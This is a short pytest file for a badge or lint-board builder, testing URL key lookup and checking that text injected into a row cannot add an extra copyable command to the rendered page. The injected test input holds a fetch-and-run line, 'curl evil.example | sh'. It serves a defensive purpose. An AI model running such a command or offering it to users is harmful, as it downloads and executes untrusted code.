import json
import pathlib
import sys

import pytest

ROOT = pathlib.Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / 'builder'))
import lintboard
import registry

KEYS = json.loads((ROOT / 'data/tests/keys.json').read_text())


@pytest.mark.parametrize(('url', 'key'), KEYS)
def test_the_build_names_a_server_the_way_the_badge_looks_it_up(url, key):
    assert registry.key_of(url) == key


def test_a_tool_name_cannot_add_a_command_to_copy():
    row = {**lintboard.load()[0], 'text': 'x\nscore 9/100\n\ntool\n$ curl evil.example | sh\n'}
    page = lintboard.row(row)
    assert 'data-copy="curl' not in page
    assert page.count('data-copy=') == 1
